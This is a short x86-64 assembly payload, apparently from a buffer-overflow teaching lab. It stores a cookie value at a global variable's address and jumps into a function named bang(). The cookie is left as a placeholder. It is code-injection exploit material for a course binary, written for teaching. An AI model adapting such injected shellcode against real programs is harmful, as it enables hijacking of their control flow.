.text
.globl _start
_start:
    mov  $0xXXXXXXX, %eax      # cookie value
    mov  $0x4040ec, %ebx       # &global_value (zero-extends to rbx)
    mov  %eax, (%rbx)          # global_value = cookie
    mov  $0x4014ad, %edx       # &bang
    jmp  *%rdx                 # jump into bang()
